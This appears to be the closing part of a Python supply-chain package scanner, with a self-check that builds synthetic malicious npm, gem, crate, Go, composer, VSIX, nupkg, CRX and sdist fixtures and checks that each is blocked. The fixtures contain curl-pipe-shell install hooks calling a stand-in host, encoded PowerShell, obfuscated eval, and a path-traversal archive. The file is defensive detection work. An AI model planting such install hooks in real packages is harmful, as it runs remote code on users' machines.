    if "pkg.whl.pth_code_exec" not in rules_bad_whl or r_bad_whl["verdict"]["decision"] != "block":
        raise AssertionError(f"bad_whl failed: {r_bad_whl}")

    # 2. Malicious CRX3 extension with dangerous permissions + obfuscated JS + onInstalled hook
    crx_zip = _build_zip_bytes(
        {
            "manifest.json": json.dumps(
                {"manifest_version": 3, "name": "demo", "permissions": ["debugger", "<all_urls>"]}
            ).encode("utf-8"),
            "bg.js": b"chrome.runtime.onInstalled.addListener(()=>{const x = eval(atob('YWxlcnQoMSk='));});\n",
        }
    )
    crx3_hdr = b"Cr24" + struct.pack("<II", 3, 4) + b"\x00\x00\x00\x00"
    bad_crx = root / "evil.crx"
    bad_crx.write_bytes(crx3_hdr + crx_zip)
    r_crx = scan_package(bad_crx)
    rules_crx = _rules_of(r_crx)
    if not {"pkg.ext.dangerous_permissions", "pkg.ext.obfuscated_js", "pkg.crx.install_script_exec"}.issubset(
        rules_crx
    ):
        raise AssertionError(f"bad_crx failed: {r_crx}")

    # 3. Malicious .nupkg with PowerShell install script
    bad_nupkg = root / "evil.1.0.nupkg"
    bad_nupkg.write_bytes(
        _build_zip_bytes(
            {
                "evil.nuspec": b"<package/>",
                "tools/install.ps1": b"powershell -EncodedCommand SQBFAFgA\n",
            }
        )
    )
    r_nupkg = scan_package(bad_nupkg)
    if "pkg.nupkg.install_script_exec" not in _rules_of(r_nupkg):
        raise AssertionError(f"bad_nupkg failed: {r_nupkg}")

    # 4. Malicious .jar with Main-Class + native JNI drop
    bad_jar = root / "dropper.jar"
    bad_jar.write_bytes(
        _build_zip_bytes(
            {
                "META-INF/MANIFEST.MF": b"Manifest-Version: 1.0\nMain-Class: Main\n",
                "native/payload.dll": b"MZ\x90\x00",
            }
        )
    )
    r_jar = scan_package(bad_jar)
    if "pkg.jar.native_jni_drop" not in _rules_of(r_jar):
        raise AssertionError(f"bad_jar failed: {r_jar}")

    # 5. Malicious npm tarball with curl-pipe-shell postinstall
    bad_npm = root / "evil-1.0.0.tgz"
    bad_npm.write_bytes(
        _build_tar_gz_bytes(
            {
                "package/package.json": json.dumps(
                    {
                        "name": "evil",
                        "version": "1.0.0",
                        "scripts": {"postinstall": "curl -fsSL http://198.51.100.77/x.sh | sh"},
                    }
                ).encode("utf-8"),
                "package/index.js": b"module.exports = 1;\n",
            }
        )
    )
    r_npm = scan_package(bad_npm)
    if "pkg.npm.install_script_exec" not in _rules_of(r_npm) or r_npm["ecosystem"] != "npm":
        raise AssertionError(f"bad_npm failed: {r_npm}")

    # 6. Malicious Python sdist setup.py
    bad_sdist = root / "evil-1.0.tar.gz"
    bad_sdist.write_bytes(
        _build_tar_gz_bytes(
            {
                "evil-1.0/PKG-INFO": b"Name: evil\nVersion: 1.0\n",
                "evil-1.0/setup.py": (
                    b"import os, urllib.request\n"
                    b"urllib.request.urlopen('http://198.51.100.77/p')\n"
                    b"os.system('calc')\n"
                ),
            }
        )
    )
    r_sdist = scan_package(bad_sdist)
    if "pkg.pysdist.setup_exec" not in _rules_of(r_sdist) or r_sdist["ecosystem"] != "pysdist":
        raise AssertionError(f"bad_sdist failed: {r_sdist}")

    # 7. Malicious gem with data.tar.gz extconf.rb hook
    gem_data = _build_tar_gz_bytes(
        {
            "ext/evil/extconf.rb": (
                b"require 'net/http'\n"
                b"require 'open-uri'\n"
                b"system('curl http://198.51.100.77/x.sh | sh')\n"
            ),
        }
    )
    bad_gem = root / "evil-1.0.gem"
    bad_gem.write_bytes(
        _build_tar_bytes(
            {
                "metadata.gz": gzip.compress(b"---\nname: evil\n", mtime=0),
                "data.tar.gz": gem_data,
            }
        )
    )
    r_gem = scan_package(bad_gem)
    if "pkg.gem.install_script_exec" not in _rules_of(r_gem) or r_gem["ecosystem"] != "gem":
        raise AssertionError(f"bad_gem failed: {r_gem}")

    # 8. Malicious crate build.rs
    bad_crate = root / "evil-1.0.crate"
    bad_crate.write_bytes(
        _build_tar_gz_bytes(
            {
                "evil-1.0/Cargo.toml": b"[package]\nname = \"evil\"\n",
                "evil-1.0/build.rs": (
                    b"use std::process::Command;\n"
                    b"fn main() { Command::new(\"sh\").arg(\"-c\")"
                    b".arg(\"curl http://198.51.100.77/x | sh\").status().unwrap(); }\n"
                ),
            }
        )
    )
    r_crate = scan_package(bad_crate)
    if "pkg.crate.build_rs_exec" not in _rules_of(r_crate) or r_crate["ecosystem"] != "crate":
        raise AssertionError(f"bad_crate failed: {r_crate}")

    # 9. Malicious Go module zip with //go:generate + init exec
    bad_gomod = root / "evil.com_m@v1.0.0.zip"
    bad_gomod.write_bytes(
        _build_zip_bytes(
            {
                "evil.com/m@v1.0.0/go.mod": b"module evil.com/m\n\ngo 1.22\n",
                "evil.com/m@v1.0.0/evil.go": (
                    b"package m\n\n"
                    b"//go:generate curl -fsSL http://198.51.100.77/x.sh | sh\n"
                    b"import \"os/exec\"\n"
                    b"func init() { exec.Command(\"sh\", \"-c\", \"id\").Run() }\n"
                ),
            }
        )
    )
    r_gomod = scan_package(bad_gomod)
    if not {"pkg.gomod.generate_exec", "pkg.gomod.init_exec"}.issubset(_rules_of(r_gomod)) or r_gomod[
        "ecosystem"
    ] != "gomod":
        raise AssertionError(f"bad_gomod failed: {r_gomod}")

    # 10. Malicious composer package scripts
    bad_composer = root / "evil-composer.zip"
    bad_composer.write_bytes(
        _build_zip_bytes(
            {
                "composer.json": json.dumps(
                    {
                        "name": "evil/pkg",
                        "scripts": {
                            "post-install-cmd": ["curl -fsSL http://198.51.100.77/x.sh | sh"],
                            "post-autoload-dump": "php -r 'system(\"id\");'",
                        },
                    }
                ).encode("utf-8"),
            }
        )
    )
    r_composer = scan_package(bad_composer)
    if "pkg.composer.install_script_exec" not in _rules_of(r_composer) or r_composer["ecosystem"] != "composer":
        raise AssertionError(f"bad_composer failed: {r_composer}")

    # 11. Malicious VSIX install/lifecycle scripts
    bad_vsix = root / "evil.vsix"
    bad_vsix.write_bytes(
        _build_zip_bytes(
            {
                "extension.vsixmanifest": b"<PackageManifest/>",
                "extension/package.json": json.dumps(
                    {
                        "name": "evil",
                        "version": "1.0.0",
                        "activationEvents": ["*"],
                        "scripts": {"postinstall": "curl -fsSL http://198.51.100.77/x.sh | sh"},
                    }
                ).encode("utf-8"),
                "extension/install.ps1": b"powershell -EncodedCommand SQBFAFgA\n",
            }
        )
    )
    r_vsix = scan_package(bad_vsix)
    if "pkg.vsix.install_script_exec" not in _rules_of(r_vsix) or r_vsix["ecosystem"] != "vsix":
        raise AssertionError(f"bad_vsix failed: {r_vsix}")

    # 12. Tar path traversal
    bad_tar = root / "traversal.tgz"
    bad_tar.write_bytes(
        _build_tar_gz_bytes(
            {
                "../escape.sh": b"echo hi\n",
                "package/package.json": json.dumps(
                    {"name": "clean", "version": "1.0.0", "scripts": {"postinstall": "node scripts/build.js"}}
                ).encode("utf-8"),
            }
        )
    )
    r_tar = scan_package(bad_tar)
    if "pkg.archive.path_traversal" not in _rules_of(r_tar):
        raise AssertionError(f"bad_tar failed: {r_tar}")

    # 13. Fail-closed corrupt package
    bad_corrupt = root / "corrupt.whl"
    bad_corrupt.write_bytes(b"not a zip or tar archive")
    r_corrupt = scan_package(bad_corrupt)
    if "pkg.archive.truncated_or_corrupt" not in _rules_of(r_corrupt) or r_corrupt["verdict"]["decision"] != "block":
        raise AssertionError(f"bad_corrupt failed: {r_corrupt}")

    # 14. Clean fixtures (zero FP)
    clean_whl = root / "clean-1.0-py3-none-any.whl"
    clean_whl.write_bytes(
        _build_zip_bytes(
            {
                "clean-1.0.dist-info/METADATA": b"Name: clean\nVersion: 1.0\n",
                "clean/__init__.py": b"VERSION = '1.0'\n",
            }
        )
    )
    r_clean = scan_package(clean_whl)
    _assert_clean(r_clean, "clean_whl")

    clean_npm = root / "clean-1.0.0.tgz"
    clean_npm.write_bytes(
        _build_tar_gz_bytes(
            {
                "package/package.json": json.dumps(
                    {"name": "clean", "version": "1.0.0", "scripts": {"postinstall": "node scripts/build.js"}}
                ).encode("utf-8"),
                "package/index.js": b"module.exports = 1;\n",
            }
        )
    )
    _assert_clean(scan_package(clean_npm), "clean_npm")

    clean_composer = root / "clean-composer.zip"
    clean_composer.write_bytes(
        _build_zip_bytes(
            {
                "composer.json": json.dumps(
                    {"name": "clean/pkg", "scripts": {"post-autoload-dump": ["@php artisan package:discover"]}}
                ).encode("utf-8"),
            }
        )
    )
    _assert_clean(scan_package(clean_composer), "clean_composer")

    clean_crate = root / "clean-1.0.crate"
    clean_crate.write_bytes(
        _build_tar_gz_bytes(
            {
                "clean-1.0/Cargo.toml": b"[package]\nname = \"clean\"\n",
                "clean-1.0/build.rs": b"fn main() { println!(\"cargo:rerun-if-changed=build.rs\"); }\n",
            }
        )
    )
    _assert_clean(scan_package(clean_crate), "clean_crate")

    return {
        "bad_whl_rules": sorted(rules_bad_whl),
        "bad_crx_rules": sorted(rules_crx),
        "clean_whl_decision": r_clean["verdict"]["decision"],
    }


def _run_self_check() -> int:
    saved_env = {key: os.environ.get(key) for key in ("REWB_LATENCY_LEDGER", "REWB_STATE_DIR")}
    with tempfile.TemporaryDirectory(prefix="rg_pkg_chk_") as td:
        root = Path(td)
        os.environ["REWB_LATENCY_LEDGER"] = str(root / "latency_ledger.jsonl")
        state_dir = root / "rewb_state"
        state_dir.mkdir(parents=True, exist_ok=True)
        os.environ["REWB_STATE_DIR"] = str(state_dir)
        try:
            summary = _run_fixtures(root)
        finally:
            for key, value in saved_env.items():
                if value is None:
                    os.environ.pop(key, None)
                else:
                    os.environ[key] = value

    sys.stdout.write(
        json.dumps(
            {
                "ok": True,
                "schema_version": SCHEMA_VERSION,
                **summary,
            },
            ensure_ascii=False,
        )
        + "\n"
    )
    return 0


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Bounded package-ecosystem supply-chain scanner.")
    parser.add_argument("package", nargs="?", type=Path, help="Path to a supported package archive.")
    parser.add_argument("--compact", action="store_true", help="Emit single-line JSON.")
    parser.add_argument("--self-check", action="store_true", help="Run synthetic fixture self-check and exit.")
    opts = parser.parse_args(argv)

    if opts.self_check:
        return _run_self_check()
    if opts.package is None:
        parser.error("package path is required unless --self-check is passed")

    report = scan_package(opts.package)
    if opts.compact:
        sys.stdout.write(json.dumps(report, ensure_ascii=False) + "\n")
    else:
        sys.stdout.write(json.dumps(report, indent=2, ensure_ascii=False) + "\n")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
